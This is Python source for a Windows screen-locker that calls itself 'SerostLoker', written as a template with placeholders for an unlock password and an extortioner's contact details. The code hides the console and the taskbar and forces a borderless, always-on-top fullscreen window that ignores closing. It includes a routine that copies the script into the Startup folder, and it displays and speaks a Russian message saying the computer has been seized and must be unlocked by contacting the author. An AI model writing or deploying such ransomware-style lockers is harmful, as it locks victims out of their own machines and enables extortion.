# Шаблон. Программа заменит {char_1}, {char_2}, {char_3} на введённые значения
characteristic_1 = "{char_1}"
characteristic_2 = "{char_2}"
characteristic_3 = "{char_3}"

import os
os.system("pip install pillow pyttsx3")
import tkinter as tk
import urllib.request
import io
import threading
from PIL import Image, ImageTk
import ctypes
import shutil
import sys
import pyttsx3
import atexit

def add_to_startup_folder():
    script_path = os.path.abspath(sys.argv[0])
    
    startup_folder = os.path.join(
        os.environ["APPDATA"],
        "Microsoft", "Windows", "Start Menu", "Programs", "Startup"
    )
    
    try:
        shutil.copy2(script_path, startup_folder)
    except Exception as e:
         print("ошибка автозагрузки!")

BG = "#ff00ff"

lines = [
    "0x73653738373",
    "0x36473627374",
    "0x54926483628",
    "0x24273457329",
    "0x92674834837",
    "SerostLoker started",
]

APPEAR_TIME = 2000   # время появления всех строк, мс (2 секунды)
HOLD_TIME = 100     # сколько строки висят после появления последней, мс (2 секунды)
STEP = APPEAR_TIME // len(lines)  # интервал между строками

labels = []

def show_line(index=0):
    """Показывает строки по одной в левом верхнем углу."""
    if index < len(lines):
        label = tk.Label(root, text=lines[index], font=("Arial", 28, "bold"),
        anchor="w", bg=BG, fg="black", bd=0, highlightthickness=0)
        label.place(x=10, y=10 + index * 50)
        labels.append(label)
        root.after(STEP, show_line, index + 1)
    else:
        # все строки показаны, ждём 2 секунды и убираем их
        root.after(HOLD_TIME, hide_lines)

def hide_lines():
    """Удаляет все строки с экрана."""
    for label in labels:
        label.destroy()
    labels.clear()



user32 = ctypes.windll.user32

def set_taskbar(visible: bool):
    mode = 5 if visible else 0  # 5 = SW_SHOW, 0 = SW_HIDE
    tray = user32.FindWindowW("Shell_TrayWnd", None)
    if tray:
        user32.ShowWindow(tray, mode)
    hwnd = 0
    while True:
        hwnd = user32.FindWindowExW(0, hwnd, "Shell_SecondaryTrayWnd", None)
        if not hwnd:
            break
        user32.ShowWindow(hwnd, mode)

ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

try:
    import winsound  # Windows
except ImportError:
    winsound = None

URL = "https://i.pinimg.com/1200x/e4/d9/83/e4d9830f88fc74289f63f1d47f33c589.jpg"
PASSWORD = characteristic_1

root = tk.Tk()
root.title("Lock")
root.attributes("-fullscreen", True)
root.overrideredirect(True)          # убрать рамку
root.attributes("-topmost", True)    # поверх всех окон
w, h = root.winfo_screenwidth(), root.winfo_screenheight()
root.geometry(f"{w}x{h}+0+0")        # на весь экран, включая зону панели

def keep_on_top():
    root.attributes("-topmost", True)
    root.lift()
    root.after(500, keep_on_top)
keep_on_top()


screen_w = root.winfo_screenwidth()
screen_h = root.winfo_screenheight()
root.geometry(f"{screen_w}x{screen_h}+0+0")

# Игнорируем закрытие окна (крестик, Alt+F4)
root.protocol("WM_DELETE_WINDOW", lambda: None)

# Загрузка и масштабирование картинки под экран
req = urllib.request.Request(URL, headers={"User-Agent": "Mozilla/5.0"})
with urllib.request.urlopen(req) as response:
    img_data = response.read()
img = Image.open(io.BytesIO(img_data)).convert("RGB")
img = img.resize((screen_w, screen_h), Image.LANCZOS)
bg_image = ImageTk.PhotoImage(img)

background = tk.Label(root, image=bg_image)
background.place(x=0, y=0, relwidth=1, relheight=1)

# Элементы, которые появятся после писка
title = tk.Label(root, text=f"""Ваша windows была заблокирована!
Попытка обойти вирус не даст вам его закрыть/удалить.
Для разблокировки напишите нам {characteristic_2}       ({characteristic_3})""", font=("Arial", 40, "bold"),
                 fg="white", bg="black")
entry = tk.Entry(root, show="*", font=("Arial", 24), width=20,
                 justify="center")
message = tk.Label(root, text="", font=("Arial", 16), fg="red", bg="black")

def check_password(event=None):
    if entry.get() == PASSWORD:
        root.destroy()
    else:
        entry.delete(0, tk.END)
        message.config(text="Неверный пароль")


def show_password_ui():
    title.place(relx=0.5, rely=0.4, anchor="center")
    entry.place(relx=0.5, rely=0.5, anchor="center")
    message.place(relx=0.5, rely=0.58, anchor="center")
    entry.bind("<Return>", check_password)
    entry.focus_force()

def say(text):
    def speak():
        engine = pyttsx3.init()
        engine.setProperty("rate", 150)
        engine.say(text)
        engine.runAndWait()
    threading.Thread(target=speak, daemon=True).start()

def beep_2_seconds():
    if winsound:
        winsound.Beep(1000, 2000)
    else:
        # Для Linux/macOS: несколько системных звуков подряд примерно на 2 секунды
        def ring(count=10):
            if count > 0:
                root.bell()
                root.after(200, ring, count - 1)
        root.after(0, ring)


def keep_on_top():
    # Периодически возвращаем окно наверх и на фокус
    root.attributes("-topmost", True)
    root.lift()
    root.after(500, keep_on_top)


# Порядок: картинка -> писк 2 сек -> текст и поле ввода
if winsound:
    threading.Thread(target=beep_2_seconds, daemon=True).start()
else:
    beep_2_seconds()

root.after(2000, lambda: say("Привет, Твой компьютер захвачен, Если тебе не насрать для разблокировки пиши в тn который написан на экране, но учти что просто так ты пароль не получишь"))
root.after(2000, show_password_ui)
root.after(500, keep_on_top)

atexit.register(set_taskbar, True)  # вернуть панель при любом выходе
set_taskbar(False)                  # скрыть панель

root.after(0, show_line)
root.mainloop()